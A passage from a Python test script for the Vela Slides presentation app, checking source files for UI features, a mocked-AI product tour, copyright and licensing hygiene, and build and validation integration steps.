    if "velaClipboardReadSlides" in slides and 'type: "INSERT_SLIDES"' in slides and "slides: arr" in slides:
        ok("F4: Ctrl+V inserts pasted slides in one batch (single undo)")
    else:
        fail("F4: paste handler does not batch-insert pasted slides")

    # ── Feature 4: reducer multi-select state ───────────────────────
    if "selectedSlideIndices" in reducer and 'case "SET_SLIDE_SELECTION"' in reducer:
        ok("F4: reducer has selectedSlideIndices + SET_SLIDE_SELECTION action")
    else:
        fail("F4: reducer missing multi-select state/action")
    if '"SET_SLIDE_SELECTION"' in reducer[reducer.index("NO_HISTORY"):reducer.index("MAX_HISTORY")]:
        ok("F4: SET_SLIDE_SELECTION excluded from undo history")
    else:
        fail("F4: SET_SLIDE_SELECTION not in NO_HISTORY")
    sel_case = reducer[reducer.index('case "SELECT"'):reducer.index('case "SET_FULLSCREEN"')]
    if "selectedSlideIndices: []" in sel_case:
        ok("F4: SELECT / SET_SLIDE_INDEX clear multi-selection")
    else:
        fail("F4: plain selection does not clear multi-selection")
    if "handleSlideRowClick" in lst and "e.shiftKey" in lst and "e.metaKey || e.ctrlKey" in lst:
        ok("F4: TOC slide rows support shift-range + cmd/ctrl-toggle select")
    else:
        fail("F4: TOC slide rows missing multi-select click logic")
    if 'data-selected={isMultiSel ? "true" : undefined}' in lst:
        ok("F4: selected rows carry data-selected marker + highlight")
    else:
        fail("F4: no data-selected marker on selected rows")

    # ── Feature 5: right-click context menu ─────────────────────────
    if "function ContextMenu(" in lst and 'testid="toc-context-menu"' in lst:
        ok("F5: reusable ContextMenu component exists (toc-context-menu)")
    else:
        fail("F5: ContextMenu component / testid missing")
    if "onContextMenu=" in lst:
        ok("F5: TOC slide row wires onContextMenu")
    else:
        fail("F5: onContextMenu not attached to slide rows")
    for tid in ["ctx-move", "ctx-duplicate", "ctx-delete", "ctx-hide"]:
        if f'testid="{tid}"' in lst:
            ok(f"F5: context menu has {tid} action")
        else:
            fail(f"F5: context menu missing {tid}")
    for act in ["MOVE_SLIDE_TO_MODULE", "DUPLICATE_SLIDE", "REMOVE_SLIDE", "TOGGLE_SLIDE_HIDDEN"]:
        if act in lst:
            ok(f"F5: context menu dispatches {act}")
        else:
            fail(f"F5: context menu does not dispatch {act}")
    # closes on outside-click / Escape
    if 'addEventListener("mousedown"' in lst and 'e.key === "Escape"' in lst:
        ok("F5: context menu closes on outside-click and Escape")
    else:
        fail("F5: context menu missing outside-click/Escape close")

    # ── Feature 6: searchable move picker ───────────────────────────
    if "function SectionPicker(" in slides and 'data-testid="section-search"' in slides:
        ok("F6: SectionPicker has an autofocused search input (section-search)")
    else:
        fail("F6: SectionPicker search input missing")
    picker = slides[slides.index("function SectionPicker("):slides.index("function SlidePanel(")]
    if "toLowerCase().includes(ql)" in picker:
        ok("F6: search filters sections case-insensitively")
    else:
        fail("F6: search does not filter sections")
    if "vela-wide-scroll" in slides and "vela-wide-scroll::-webkit-scrollbar{width:10px}" in imports:
        ok("F6: scoped wider scrollbar class (.vela-wide-scroll) applied to picker")
    else:
        fail("F6: wide-scrollbar scoped class missing")
    if "::-webkit-scrollbar{width:5px}" in imports:
        ok("F6: global scrollbar width unchanged (5px)")
    else:
        fail("F6: global scrollbar width was altered")
    if "data-scroll-container" in picker and "onWheel={(e) => e.stopPropagation()}" in picker:
        ok("F6: picker scroll list marked data-scroll-container + stops wheel (no slide change)")
    else:
        fail("F6: wheel over picker not isolated from slide-nav")
    # move popover reuses SectionPicker
    if "<SectionPicker" in slides and 'data-testid="move-picker"' in slides:
        ok("F6: move-to-module popover renders SectionPicker")
    else:
        fail("F6: move popover does not reuse SectionPicker")

    # help text mentions multi-select
    if "Multi-select slides" in appjs:
        ok("F4/F5: help dialog documents multi-select + right-click menu")
    else:
        fail("F4/F5: help dialog not updated")


# ━━━ CR: TOC keyboard tree + collapsed marker + gallery title cards ━━━

def test_toc_nav_and_gallery_titlecards():
    print("\n── TOC keyboard tree / collapsed marker / gallery title cards ──")

    reducer = open(os.path.join(PARTS_DIR, "part-reducer.jsx"), encoding="utf-8").read()
    # part-slides.jsx was split (SlidePanel now lives in part-slidepanel.jsx);
    # the CR2 global-handler guard check spans both, so concatenate in build
    # order to search across them (the GalleryView..TeacherMessage slice below
    # stays fully inside part-slides.jsx either way).
    slides  = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-slides.jsx", "part-slidepanel.jsx")
    )
    lst     = open(os.path.join(PARTS_DIR, "part-list.jsx"), encoding="utf-8").read()
    appjs   = open(os.path.join(PARTS_DIR, "part-app.jsx"), encoding="utf-8").read()

    # ── CR2 A: collapse state lifted into the reducer ──
    if "collapsedSections: []" in reducer:
        ok("CR2: reducer init has collapsedSections view-state")
    else:
        fail("CR2: reducer init missing collapsedSections")
    if 'case "TOGGLE_SECTION_COLLAPSE"' in reducer and 'case "SET_SECTION_COLLAPSED"' in reducer:
        ok("CR2: reducer has TOGGLE_SECTION_COLLAPSE + SET_SECTION_COLLAPSED actions")
    else:
        fail("CR2: reducer missing collapse actions")
    no_hist = reducer[reducer.index("NO_HISTORY"):reducer.index("MAX_HISTORY")]
    if '"TOGGLE_SECTION_COLLAPSE"' in no_hist and '"SET_SECTION_COLLAPSED"' in no_hist:
        ok("CR2: collapse actions excluded from undo history")
    else:
        fail("CR2: collapse actions not in NO_HISTORY")
    # local useState collapse must be gone from ModuleList (single source of truth)
    if "useState(() => new Set())" not in lst and "collapsedSections" in lst:
        ok("CR2: ModuleList reads collapsedSections prop (no local collapse useState)")
    else:
        fail("CR2: ModuleList still owns local collapse state")
    if "collapsedSections={state.collapsedSections}" in appjs:
        ok("CR2: ModuleList wired to state.collapsedSections in part-app")
    else:
        fail("CR2: part-app does not thread collapsedSections")

    # ── CR2 B: roving ARIA tree ──
    if 'role="tree"' in lst and 'role="group"' in lst and 'role="treeitem"' in lst:
        ok("CR2: ARIA tree/group/treeitem roles present in TOC")
    else:
        fail("CR2: TOC ARIA tree roles missing")
    if "aria-expanded" in lst and "aria-selected" in lst and "tabIndex={isFocused" in lst:
        ok("CR2: section header exposes aria-expanded/selected + roving tabIndex")
    else:
        fail("CR2: header missing aria-expanded/roving tabIndex")
    if 'data-testid="toc-section-header"' in lst:
        ok("CR2: section header has stable toc-section-header test-id")
    else:
        fail("CR2: toc-section-header test-id missing")

    # ── CR2 C: disclosure keys ──
    if "onHeaderKeyDown" in lst and 'k === "ArrowRight"' in lst and 'k === "ArrowLeft"' in lst:
        ok("CR2: header onKeyDown implements Right/Left disclosure")
    else:
        fail("CR2: header disclosure keys missing")
    # Selection-follows-focus: slide-row arrows now DRIVE the real slide selection
    # (one cursor), not a separate roaming focus ring.
    if "onSlideRowKeyDown" in lst and "nav.moveSelection" in lst and "e.stopPropagation()" in lst:
        ok("CR2: slide-row arrows drive the real selection (selection-follows-focus)")
    else:
        fail("CR2: slide-row selection-follows-focus nav missing")
    # Ctrl/Cmd collapse-all mirror
    if "all: true" in lst and "ids: nav.allIds" in lst:
        ok("CR2: Ctrl/Cmd+Left/Right mirror collapse/expand all")
    else:
        fail("CR2: Ctrl/Cmd collapse-all keyboard mirror missing")
    # belt-and-suspenders guard in the global handler
    if 'closest("[role=tree]")' in slides:
        ok("CR2: global slide-nav handler bails when a treeitem holds focus")
    else:
        fail("CR2: global handler missing tree-focus guard")

    # ── CR2 D: collapsed current-slide marker (the core fix) ──
    if "showMarker" in lst and 'data-testid="toc-collapsed-marker"' in lst:
        ok("CR2 core: collapsed header renders k/N current-slide marker (toc-collapsed-marker)")
    else:
        fail("CR2 core: collapsed-header marker missing")
    if "collapsed && selected && hasSlides" in lst:
        ok("CR2 core: marker only shows on the collapsed section holding the active slide")
    else:
        fail("CR2 core: marker gating condition missing")
    if "borderLeft: `2px solid ${showMarker ? T.accent" in lst:
        ok("CR2 core: accent left-border marks the collapsed active section")
    else:
        fail("CR2 core: accent marker border missing")

    # ── CR1: gallery renders section title cards ──
    gv = slides[slides.index("function GalleryView("):slides.index("function TeacherMessage(")]
    if "item.presentCard" in gv and "buildTitleCardSlide(item, lane, branding)" in gv:
        ok("CR1: gallery allSlides prepends buildTitleCardSlide for presentCard sections")
    else:
        fail("CR1: gallery does not include section title cards")
    if "isTitleCard: true" in gv and 'data-testid={s.isTitleCard ? "gallery-title-card"' in gv:
        ok("CR1: title-card thumbnails tagged + carry gallery-title-card test-id")
    else:
        fail("CR1: title-card thumbnails not tagged/test-id'd")
    if "if (!s.isTitleCard) counts[s.itemId]" in gv:
        ok("CR1: virtual title cards excluded from the module slide count")
    else:
        fail("CR1: title cards inflate module count")
    if 's.isTitleCard ? null :' in gv and "s.isTitleCard ? undefined :" in gv:
        ok("CR1: title cards are non-draggable (excluded from drag hit-testing)")
    else:
        fail("CR1: title cards not excluded from drag")


# ━━━ Product tour contract ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_product_tour():
    print("\n── Product Tour ──")
    demo_path = os.path.join(PARTS_DIR, "part-demo.jsx")
    ui_path = os.path.join(PARTS_DIR, "part-uitest2.jsx")
    try:
        demo = open(demo_path, encoding="utf-8").read()
        ui = open(ui_path, encoding="utf-8").read()
    except OSError as e:
        fail("Product tour source readable", str(e))
        return

    order_match = re.search(r"const DEMO_SCENE_ORDER = Object\.freeze\(\[(.*?)\]\);", demo, re.S)
    expected = [
        "Vela Slides",
        "Shape the Story",
        "Edit Text, Live",
        "Show a Process",
        "Explain the Data",
        "Compare, Funnel & Cycle",
        "Numbers, Matrix & Checklist",
        "Rich Column Layouts",
        "See the Whole Deck",
        "Brand & Guidelines",
        "Comment & Review",
        "Present with Confidence",
        "Student & Audience Tools",
        "Use the Presenter Dashboard",
        "Improve, Edit with AI & Variants",
        "Work with Vera",
        "Vela CLI & Skill",
        "Bring Your Own Agent",
        "Export a Print-Ready PDF",
        "Export Editable PowerPoint",
        "Ready to Build",
    ]
    titles = re.findall(r'"([^"]+)"', order_match.group(1)) if order_match else []
    if titles == expected and len(expected) >= 20:
        ok(f"Product tour has the approved {len(expected)}-scene product story")
    else:
        fail("Product tour scene order", repr(titles))

    if ('const DEMO_EDIT_TEXT = "Text, Bullets & Quotes — edited live";' in demo
            and "_demoTypeWithMistakes(ctx, (text) => { editable.textContent = text; }, DEMO_EDIT_TEXT)" in demo
            and 'subtitle: "Edit text directly on the slide.' in demo
            and 'textContent === DEMO_EDIT_TEXT' in ui
            and '_demoKey("Escape"); // cancels the edit' in demo):
        ok("Product tour shows a typed, corrected, temporary inline edit that reverts")
    else:
        fail("Product tour visible inline edit")

    if demo.count("_demoTypeWithMistakes(ctx,") >= 2 and "shown = shown.slice(0, -1);" in demo:
        ok("Product tour uses the same typo-and-correction typing for inline edit and the Vera prompt")
    else:
        fail("Product tour typed-with-mistakes coverage")

    scene_region = demo.split("function buildDemoScenes(ctx)", 1)[-1].split("const getDemoPlan", 1)[0]
    durations = [int(x) for x in re.findall(r"\bduration:\s*(\d+)", scene_region)]
    total = sum(durations)
    if len(durations) == len(expected) and len(durations) >= 20 and 60000 <= total <= 120000:
        ok(f"Product tour has {len(durations)} scenes at a planned duration of {total / 1000:.0f}s")
    else:
        fail("Product tour duration budget", f"{len(durations)} scenes, {total}ms")

    dangerous = {
        "direct live AI call": r"\b(callVera|callClaudeAPI|_demoSendToVera)\b",
        "improve/variants clicked": r"_demoClick\((improve|variants)\)",
        "download action": r"\.download\s*\(|\bDOWNLOAD\b",
        "external link": r"window\.open\s*\(",
    }
    hits = [label for label, pattern in dangerous.items() if re.search(pattern, demo)]
    if not hits:
        ok("Product tour does not call live AI, click Improve/Variants, download, or open links")
    else:
        fail("Product tour safe automatic actions", ", ".join(hits))

    if ("_demoFind(\"[data-testid='pdf-export-start']\")" in demo and "_demoFind(\"[data-testid='pptx-export-start']\")" in demo):
        ok("Product tour starts both exports itself (rather than relying on default choose-phase UI)")
    else:
        fail("Product tour export-start wiring")

    engine = open(os.path.join(PARTS_DIR, "part-engine.jsx"), encoding="utf-8").read()
    step_region = engine.split("async function callVeraStep", 1)[-1].split("// VELA:DEV-ONLY:BEGIN", 1)[0]
    mock_guard = 'document.documentElement.dataset.velaDemoRunning === "true"' in step_region
    mock_pos = step_region.find("window.__velaDemoAI")
    live_pos = step_region.find("callClaudeAPI(")
    guard_before_live = 0 <= mock_pos < live_pos
    deterministic_mock = all(token in demo for token in [
        "DEMO_AI_PROMPT",
        "DEMO_AI_RESPONSE",
        'tool: "deck_stats"',
        "getStats: () => ({ stepCalls, liveCalls: 0 })",
    ])
    if mock_guard and guard_before_live and deterministic_mock:
        ok("Product tour Vera turn is deterministic and cannot reach live AI")
    else:
        fail("Product tour mock AI isolation")

    lease_test_name = "AI activity leases release for mocked API and Teacher timeout work"
    lease_test_fenced = (
        "// VELA:DEV-ONLY:BEGIN\n// Exercise the real shared lease wrappers" in engine
        and "window.__velaAILeaseTest = velaRunAILeaseTests;" in engine
        and lease_test_name in ui
    )
    if lease_test_fenced:
        ok("Mocked AI lease behavior is covered by the DEV-only real-browser test surface")
    else:
        fail("Mocked AI lease behavior test surface")

    vera_idx = expected.index("Work with Vera")
    cli_idx = expected.index("Vela CLI & Skill")
    vera_scene = scene_region.split(f"title: DEMO_SCENE_ORDER[{vera_idx}]", 1)[-1].split(f"title: DEMO_SCENE_ORDER[{cli_idx}]", 1)[0]
    if ("const DEMO_AI_READY_TIMEOUT_MS = 6000;" in demo
            and vera_scene.count("DEMO_AI_READY_TIMEOUT_MS") == 1
            and "ctx.getState().chatMessages" not in vera_scene
            and '_demoFindAll("[data-testid=\'vera-chat-response\']")' in vera_scene
            and ".some((response)" in vera_scene
            and "data-tool-name='deck_stats'" in vera_scene
            and "_demoTypeWithMistakes(ctx, (text) => _demoSetInput(input, text), DEMO_AI_PROMPT)" in vera_scene):
        ok("Product tour types the Vera prompt and waits once on the visible response and tool trace")
    else:
        fail("Product tour Vera readiness contract")

    app = open(os.path.join(PARTS_DIR, "part-app.jsx"), encoding="utf-8").read()
    reducer = open(os.path.join(PARTS_DIR, "part-reducer.jsx"), encoding="utf-8").read()
    cleanup_contract = all(token in demo for token in [
        "_demoInstallMockAI()",
        "_demoRemoveMockAI()",
        "RESTORE_DEMO_STATE",
        "mockAI: mockStats",
        "_demoCloseBrandingPanel()",
        "_demoCloseEditToggle()",
        "DEMO_DECK_SIGNATURE",
        "DEMO_DECK_FINGERPRINT",
        "_demoHasUnsavedUiDraft()",
    ])
    persistence_guards = all(token in app for token in [
        'const demoSaveLocked = () => document.documentElement.dataset.velaDemoRunning === "true"',
        "if (!loaded.current || demoSaveLocked()",
        "requestPostDemoFlushRef.current",
    ])
    if cleanup_contract and persistence_guards and 'case "RESTORE_DEMO_STATE"' in reducer:
        ok("Product tour removes its AI mock, restores chat, and suppresses saved changes")
    else:
        fail("Product tour mock cleanup and persistence guard")

    save_effect = app.split("// Send deck changes to local server", 1)[-1].split("// Receive deck updates", 1)[0]
    clear_pos = save_effect.find("clearTimeout(localSyncTimer.current)")
    guard_pos = save_effect.find("if (!VELA_LOCAL_MODE")
    if 0 <= clear_pos < guard_pos and "return () => clearTimeout(localSyncTimer.current)" in save_effect:
        ok("Local sync cancels stale deck-save timers before every guard return and on cleanup")
    else:
        fail("Local sync stale save cancellation")

    if ("requestPostDemoFlush" in app
            and "requestPostDemoFlush?.(flushRequest)" in demo
            and "Post-unlock flush saves restored state and the replacement deck" in ui):
        ok("Product tour post-unlock persistence has behavioral browser coverage")
    else:
        fail("Product tour post-unlock persistence coverage")

    imports_src = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    epoch_contract = (
        reducer.count("_deckEpoch: nextDeckEpoch(state)") == 3
        and reducer.count("_deckEpoch: hist.present._deckEpoch") == 2
        and "_deckEpoch, veraMode" in imports_src
        and "lastDebug, _deckEpoch, ...rest" in imports_src
        and "if (!sameDeck()) return false;" in demo
        and "lockAcquired = true;" in demo
    )
    if epoch_contract:
        ok("Deck epoch is private, monotonic across replacement actions, and guarded during tour restore")
    else:
        fail("Product tour private deck epoch contract")

    fixture_region = imports_src.split("// VELA:DEV-ONLY:BEGIN", 1)[-1].split("// VELA:DEV-ONLY:END", 1)[0]
    if ("const VELA_TEST_STARTUP_PATCH" in fixture_region
            and "sanitized.deckTitle = sanitizeDeckTitle(raw.deckTitle);" in app
            and "restoreStartupDeck" in app):
        ok("Product tour tests restore the immutable pre-ingress startup fixture through real sanitization")
    else:
        fail("Product tour startup fixture isolation")

    cleanup_tokens = [
        "new AbortController()",
        "controllerRef.current?.abort()",
        "finally",
        "restoreSnapshot(snapshot)",
        "delete document.documentElement.dataset.velaDemoRunning",
        "elapsedMs: Date.now() - started",
        "ui.setPdfExport(false)",
    ]
    missing_cleanup = [token for token in cleanup_tokens if token not in demo]
    if not missing_cleanup:
        ok("Product tour stop/skip cancellation and state restoration are wired")
    else:
        fail("Product tour cleanup contract", f"missing: {missing_cleanup}")

    cue_names = set(re.findall(r'_demoCue\("([^"]+)"\)', demo))
    expected_cues = {
        "outline", "inline-edit", "flow", "data", "layouts-1", "layouts-2", "columns", "gallery",
        "smart-merge", "branding", "comments", "present", "student", "presenter", "ai-editing", "batch-edit", "vera",
        "cli", "desktop", "pdf-export", "pptx-export",
    }
    if expected_cues.issubset(cue_names) and len(expected_cues) >= 20 and 'uiSuite("Product Tour"' in ui:
        ok(f"Product tour tests cover all {len(expected_cues)} main showcased states")
    else:
        fail("Product tour showcased-state coverage", f"cues={sorted(cue_names)}")

    version_match = re.search(r'const VELA_VERSION\s*=\s*"([^"]+)"', imports_src)
    if (version_match
            and 'const DEMO_DISCLOSURE = "Vela Slides is a Dark Software Factory experiment. Code is written and reviewed by AI models.";' in demo
            and "v{VELA_VERSION}" in demo
            and "{DEMO_DISCLOSURE}" in demo
            and 'data-testid="demo-disclosure"' in demo):
        ok("Product tour opens on the runtime version and the exact disclosure line")
    else:
        fail("Product tour opening version/disclosure contract")

    badge_match = re.search(r"const DEMO_FEATURE_BADGES = Object\.freeze\(\[(.*?)\]\);", demo, re.S)
    badges = re.findall(r'\{\s*scene:\s*"([^"]+)",\s*version:\s*"([^"]+)",\s*label:\s*"([^"]+)"', badge_match.group(1)) if badge_match else []
    changelog_match = re.search(r"const VELA_CHANGELOG = \[(.*?)\n\];", imports_src, re.S)
    changelog_src = changelog_match.group(1) if changelog_match else ""
    bad_badges = []
    for scene, version, label in badges:
        if scene not in expected:
            bad_badges.append(f"{scene}: not a tour scene")
            continue
        try:
            major, minor = (float(p) for p in version.split("."))
        except ValueError:
            bad_badges.append(f"{version}: not a version number")
            continue
        if major < 13 or (major == 13 and minor <= 0):
            bad_badges.append(f"{version}: not post-13.0")
            continue
        entry_match = re.search(r'\{\s*v:\s*"' + re.escape(version) + r'"', changelog_src)
        if not entry_match:
            bad_badges.append(f"{version}: not found in VELA_CHANGELOG")
    if len(badges) >= 5 and not bad_badges:
        ok(f"Product tour shows {len(badges)} NEW badges for verified post-13.0 changelog features")
    else:
        fail("Product tour NEW badges", f"count={len(badges)} problems={bad_badges}")

    slidepanel = open(os.path.join(PARTS_DIR, "part-slidepanel.jsx"), encoding="utf-8").read()
    pdf_src = open(os.path.join(PARTS_DIR, "part-pdf.jsx"), encoding="utf-8").read()
    modals = open(os.path.join(PARTS_DIR, "part-app-modals.jsx"), encoding="utf-8").read()
    chat = open(os.path.join(PARTS_DIR, "part-chat.jsx"), encoding="utf-8").read()
    list_src = open(os.path.join(PARTS_DIR, "part-list.jsx"), encoding="utf-8").read()
    slides_src = open(os.path.join(PARTS_DIR, "part-slides.jsx"), encoding="utf-8").read()
    stable_ids = [
        "run-demo", "demo-overlay", "demo-card", "demo-title", "demo-step", "demo-skip", "demo-stop", "demo-new-badge", "demo-disclosure",
        "vera-chat-input", "vera-chat-send", "vera-chat-response", "vera-tool-trace",
        "toc-tree", "gallery-close", "editor-gallery-toggle", "presenter-toggle", "presenter-view",
        "student-toggle", "present-edit-toggle", "brand-toggle", "branding-panel", "batch-edit-panel", "comments-toggle",
        "export-pptx-menu-item", "pptx-export-modal", "pptx-export-start", "pptx-export-preview", "pptx-export-done",
        "pptx-export-download",
        "export-pdf-menu-item", "pdf-export-modal", "pdf-export-start", "pdf-export-preview", "pdf-export-download",
    ]
    combined = demo + app + chat + slidepanel + pdf_src + modals + list_src + slides_src
    missing_ids = [testid for testid in stable_ids if f'data-testid="{testid}"' not in combined]
    if not missing_ids:
        ok("Product tour has stable browser test IDs for every showcased surface")
    else:
        fail("Product tour test IDs", f"missing: {missing_ids}")

    if "prefers-reduced-motion: reduce" in demo and 'transition = reducedMotion ? "none"' in demo:
        ok("Product tour respects reduced-motion preference")
    else:
        fail("Product tour reduced-motion behavior")

    closing_copy_ok = (
        "Your story. Built at AI speed." in demo
        and "Create, refine, present, and export with Vela Slides." in demo
        and "Ready to build" not in demo
        and "Start with a clear story. Vela keeps it structured from edit to export." not in demo
    )
    if closing_copy_ok:
        ok("Product tour closing scene uses the approved headline and supporting line")
    else:
        fail("Product tour closing scene copy")

    # Callout-jump fix: a target scene's card must stay hidden while its rect
    # is null (masked corner-jump), reveal on the first real rect, and reveal
    # anyway after a short bounded number of poll ticks so a target that never
    # mounts does not hide its scene for the full duration.
    jump_fix_tokens = [
        "const DEMO_TARGET_FALLBACK_TICKS = 3;",
        "pending: hasFnTarget && !rect,",
        "if (pending) return (",
        'data-demo-pending="true"',
        'data-testid="demo-card"',
        "pending: false }) : prev);",
        "pollTicks >= DEMO_TARGET_FALLBACK_TICKS",
    ]
    missing_jump_fix = [token for token in jump_fix_tokens if token not in demo]
    if not missing_jump_fix:
        ok("Product tour target scenes hide the card until a real target rect (or a short bounded fallback) is known")
    else:
        fail("Product tour callout-position fix", f"missing: {missing_jump_fix}")

    blocks = open(os.path.join(PARTS_DIR, "part-blocks.jsx"), encoding="utf-8").read()
    if '<line x1={`${x2}%`}' in blocks and '<line x1="4" y1={`${y2}%`}' in blocks and 'd={`M ${x2}%' not in blocks:
        ok("Gallery showcase flow loops use valid SVG line geometry")
    else:
        fail("Gallery showcase flow-loop SVG geometry")

    # DEMO_MAP.md is the generated, complete feature index for the tour (mirrors
    # the src/parts/CODEMAP.md freshness gate) — regenerate in the same commit
    # as any DEMO_FEATURES/scene/cue change: python3 tools/vela-dev/scripts/demo-map.py
    demo_map_script = os.path.join(DEV_SCRIPTS, "demo-map.py")
    result = subprocess.run([sys.executable, demo_map_script, "--check"], capture_output=True, text=True)
    if result.returncode == 0:
        ok("DEMO_MAP.md is fresh and DEMO_FEATURES passes its validation")
    else:
        fail("DEMO_MAP.md freshness/validation", (result.stdout + result.stderr).strip())

    demo_map = runpy.run_path(demo_map_script)
    if not demo_map["source_has_test_id"]("[data-testid='missing-hook']", 'data-testid={testid}', ""):
        ok("DEMO_MAP validation rejects an unrelated dynamic data-testid attribute")
    else:
        fail("DEMO_MAP exact test ID validation")

    mapped_features = demo_map["parse_features"](demo)
    registered_cues = {feature["cue"] for feature in mapped_features}
    emitted_cues = set(demo_map["parse_emitted_cues"](demo))
    if registered_cues == emitted_cues and "batch-edit" in registered_cues:
        ok("DEMO_MAP registers every emitted cue exactly, including batch edit")
    else:
        fail("DEMO_MAP emitted cue equality", f"registered={sorted(registered_cues)} emitted={sorted(emitted_cues)}")


# ━━━ IP Hygiene Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_ip_hygiene():
    print("\n── IP Hygiene Tests ──")

    # 1. Copyright header in EVERY part-file (count dynamically — a hardcoded count
    #    hid part-pptx.jsx's missing header: 13 files had it, the 14th didn't, and the
    #    check only asserted "13 present" rather than "all present").
    part_jsx = sorted(f for f in os.listdir(PARTS_DIR) if f.endswith(".jsx"))
    copyright_count = sum(
        1 for f in part_jsx
        if "© 2025-present Rui Quintino" in open(os.path.join(PARTS_DIR, f), encoding="utf-8").readline()
    )
    if copyright_count == len(part_jsx):
        ok(f"Copyright header in all {copyright_count}/{len(part_jsx)} part-files")
    else:
        missing = [f for f in part_jsx
                   if "© 2025-present Rui Quintino" not in open(os.path.join(PARTS_DIR, f), encoding="utf-8").readline()]
        fail("Copyright headers", f"only {copyright_count}/{len(part_jsx)} files — missing: {missing}")

    # 2. Copyright header in build scripts
    script_count = 0
    for f, sdir in [("concat.py", DEV_SCRIPTS), ("assemble.py", SCRIPTS), ("validate.py", SCRIPTS)]:
        path = os.path.join(sdir, f)
        if os.path.exists(path):
            content = open(path, encoding="utf-8").read()[:200]
            if "© 2025-present Rui Quintino" in content:
                script_count += 1
    if script_count == 3:
        ok(f"Copyright header in all {script_count}/3 build scripts")
    else:
        fail(f"Script copyright headers", f"only {script_count}/3")

    # 3. NOTICE file exists with dependency audit
    notice_path = os.path.join(REPO_ROOT, "NOTICE")
    if os.path.exists(notice_path):
        content = open(notice_path, encoding="utf-8").read()
        has_deps = all(d in content for d in ["React", "lucide-react", "html2canvas", "MIT", "ISC"])
        if has_deps:
            ok("NOTICE file present with dependency audit")
        else:
            fail("NOTICE file", "missing expected dependencies")
    else:
        fail("NOTICE file exists")

    # 4. CLA in CONTRIBUTING.md
    contrib_path = os.path.join(REPO_ROOT, "CONTRIBUTING.md")
    if os.path.exists(contrib_path):
        content = open(contrib_path, encoding="utf-8").read()
        has_cla = "Contributor License Agreement" in content and "Signed-off-by" in content
        has_ai = "AI-Generated" in content or "AI-generated" in content or "ai-generated" in content.lower()
        if has_cla:
            ok("CONTRIBUTING.md has CLA with sign-off requirement")
        else:
            fail("CONTRIBUTING.md CLA", "missing CLA section")
        if has_ai:
            ok("CONTRIBUTING.md has AI-generated code disclosure policy")
        else:
            fail("CONTRIBUTING.md AI disclosure")
    else:
        fail("CONTRIBUTING.md exists")

    # 5. LICENSE has commercial contact
    license_path = os.path.join(REPO_ROOT, "LICENSE")
    if os.path.exists(license_path):
        content = open(license_path, encoding="utf-8").read()
        if "info@agentia.pt" in content:
            ok("LICENSE has commercial licensing contact")
        else:
            fail("LICENSE commercial contact", "missing info@agentia.pt")
    else:
        fail("LICENSE exists")

    # 6. No personal info leaks (only copyright + LinkedIn in app footer)
    all_jsx = ""
    for f in os.listdir(PARTS_DIR):
        if f.endswith(".jsx"):
            all_jsx += open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
    rui_refs = [m.start() for m in re.finditer(r"Rui Quintino", all_jsx)]
    # Should only appear in copyright header lines and app footer (linkedin link)
    non_header = [r for r in rui_refs if "© 2025" not in all_jsx[max(0,r-80):r] and "linkedin" not in all_jsx[max(0,r-200):r+100].lower() and "Created by" not in all_jsx[max(0,r-150):r]]
    if not non_header:
        ok("'Rui Quintino' only in copyright headers and footer")
    else:
        fail("Name leak", f"found {len(non_header)} non-header/footer reference(s)")


# ━━━ Integration Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_integration():
    print("\n── Integration Tests ──")

    tmpdir = tempfile.mkdtemp(prefix="vela-test-")

    try:
        # 1. Concat builds successfully
        out_template = os.path.join(tmpdir, "vela-built.jsx")
        result = subprocess.run(
            [sys.executable, os.path.join(DEV_SCRIPTS, "concat.py"), PARTS_DIR, out_template],
            capture_output=True, text=True
        )
        if result.returncode == 0 and os.path.exists(out_template):
            ok("concat.py builds monolith from parts")
            size_kb = os.path.getsize(out_template) // 1024
            if size_kb > 100:
                ok(f"Built template is {size_kb}KB (sanity check >100KB)")
            else:
                fail(f"Template size sanity", f"only {size_kb}KB")
        else:
            fail("concat.py builds", result.stderr.strip())
            return  # can't continue without template

        # 2. Built template has STARTUP_PATCH marker
        built = open(out_template, encoding="utf-8").read()
        if "const STARTUP_PATCH = null;" in built:
            ok("Built template has STARTUP_PATCH marker")
        else:
            fail("Built template STARTUP_PATCH marker")

        # 3. Validate demo deck
        starter = os.path.join(EXAMPLES, "vela-demo.vela")
        result = subprocess.run(
            [sys.executable, os.path.join(SCRIPTS, "validate.py"), starter],
            capture_output=True, text=True
        )
        if result.returncode == 0:
            ok("validate.py passes on vela-demo.vela")
        else:
            fail("validate.py on vela-demo.vela", result.stdout + result.stderr)

        # 3b. A deck over the Claude.ai artifact save cap gets a clear warning
        # from validate.py and assemble.py; the demo deck does not.
        if "Claude.ai" in (result.stdout + result.stderr):
            fail("validate.py size warning on a small deck", result.stdout + result.stderr)
        big = json.load(open(starter, encoding="utf-8"))
        big["lanes"][0]["items"][0]["slides"][0].setdefault("blocks", []).append(
            {"type": "image", "src": "data:image/gif;base64," + "A" * 5_200_000})
        big_path = os.path.join(tmpdir, "big-deck.vela")
        with open(big_path, "w", encoding="utf-8") as f:
            json.dump(big, f)
        for script, extra in (("validate.py", []), ("assemble.py", [os.path.join(tmpdir, "big.jsx")])):
            r = subprocess.run([sys.executable, os.path.join(SCRIPTS, script), big_path, *extra],
                               capture_output=True, text=True, env={**os.environ, "PYTHONPATH": SCRIPTS})
            out = r.stdout + r.stderr
            if "Claude.ai" in out and "5 MB" in out:
                ok(f"{script} warns that a >5 MB deck will not save in a Claude.ai artifact")
            else:
                fail(f"{script} size warning", out[-400:])

        # 4. Assemble produces a valid artifact
        out_artifact = os.path.join(tmpdir, "assembled.jsx")
        result = subprocess.run(
            [sys.executable, os.path.join(SCRIPTS, "assemble.py"), starter, out_artifact],
            capture_output=True, text=True,
            env={**os.environ, "PYTHONPATH": SCRIPTS}
        )
        if result.returncode == 0 and os.path.exists(out_artifact):
            artifact = open(out_artifact, encoding="utf-8").read()
            # Check that STARTUP_PATCH was replaced with actual data
            if "const STARTUP_PATCH = null;" not in artifact and "const STARTUP_PATCH = {" in artifact:
                ok("assemble.py injects deck data into template")
            else:
                fail("assemble.py injection", "STARTUP_PATCH not replaced")
            # Check artifact size is larger than template (deck data was added)
